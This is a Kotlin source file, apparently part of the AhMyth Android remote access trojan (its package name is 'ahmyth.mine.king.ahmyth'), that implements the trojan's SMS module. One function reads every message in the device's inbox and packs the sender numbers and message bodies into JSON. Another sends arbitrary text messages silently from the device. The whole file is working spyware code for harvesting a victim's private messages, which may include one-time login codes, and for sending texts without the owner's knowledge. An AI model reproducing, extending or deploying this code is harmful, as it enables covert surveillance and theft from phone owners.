package ahmyth.mine.king.ahmyth

import android.content.ContentResolver
import android.database.Cursor
import android.net.Uri
import android.provider.ContactsContract
import android.telephony.SmsManager
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject

object SMSManager {

    private const val TAG = "SMSManager"

    fun getSMSList(): JSONObject? {
        return try {
            val smsList = JSONObject()
            val list = JSONArray()

            val uri = Uri.parse("content://sms/inbox")
            val context = MainService.getContextOfApplication() ?: return null
            val cursor = context.contentResolver.query(uri, null, null, null, null) ?: return smsList.put("smsList", list)

            try {
                while (cursor.moveToNext()) {
                    val sms = JSONObject()
                    val addressIndex = cursor.getColumnIndex("address")
                    val bodyIndex = cursor.getColumnIndexOrThrow("body")

                    val address = cursor.getString(addressIndex)
                    val body = cursor.getString(bodyIndex)

                    sms.put("phoneNo", address)
                    sms.put("msg", body)
                    list.put(sms)
                }
            } finally {
                cursor.close()
            }

            smsList.put("smsList", list)
            Log.e("sms", "done collecting")
            smsList
        } catch (e: Exception) {
            Log.e(TAG, "Error getting SMS list", e)
            null
        }
    }

    fun sendSMS(phoneNo: String, message: String): Boolean {
        return try {
            val smsManager = SmsManager.getDefault()
            smsManager.sendTextMessage(phoneNo, null, message, null, null)
            true
        } catch (e: Exception) {
            Log.e(TAG, "Error sending SMS", e)
            false
        }
    }
}